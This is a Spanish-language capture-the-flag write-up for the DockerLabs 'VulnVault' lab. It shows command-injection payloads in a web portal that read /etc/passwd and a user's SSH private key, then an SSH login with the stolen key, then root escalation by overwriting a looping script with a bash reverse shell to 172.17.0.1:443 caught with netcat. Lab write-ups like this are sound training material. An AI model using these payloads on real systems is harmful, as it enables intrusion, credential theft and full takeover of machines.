# 🕵️ Writeup — *VulnVault* (DockerLabs)

## 1) Nmap
```bash
nmap -sS -sV -sc -p- 172.17.0.2
```
**Puertos:**  
- `22/tcp (SSH)`  
- `80/tcp (HTTP)`  

---

## 2) Enumeración web
Al acceder a `http://172.17.0.2/` se observa un portal para **generar reportes**.  
Se prueba inyección de comandos en un campo del portal:  
```
; whoami
```
**Resultado:** `www-data`.  

Se confirma RCE (Remote Command Execution).  

---

## 3) Obtención de usuario
Se lee `/etc/passwd`:
```
; cat /etc/passwd
```
**Resultado:** aparece el usuario `samara`.

Se extrae la clave privada SSH del usuario:
```
; cat /home/samara/.ssh/id_rsa
```
Se copia el contenido a un archivo `id_rsa` en el atacante y se ajustan permisos:
```bash
chmod 600 id_rsa
```

Conexión vía SSH:
```bash
ssh -i id_rsa samara@172.17.0.2
```

---

## 4) Privilegios
`sudo -l` no está disponible.  
Se listan procesos en ejecución:
```bash
ps aux
```
**Resultado:** se observa un script en bucle:
```
/usr/local/bin/echo.sh
```

---

## 5) Escalada
Se edita el script `/usr/local/bin/echo.sh` y se reemplaza por:
```bash
#!/bin/bash
bash -i >& /dev/tcp/172.17.0.1/443 0>&1
```

Se da permiso de ejecución si fuera necesario:
```bash
chmod +x /usr/local/bin/echo.sh
```

En el atacante, se prepara escucha:
```bash
nc -lvnp 443
```

Cuando el script se ejecute, se obtiene **reverse shell como root**.

---

## 6) Verificación
```bash
whoami
id
```
**Salida esperada:**
```
root
uid=0(root) gid=0(root) groups=0(root)
```
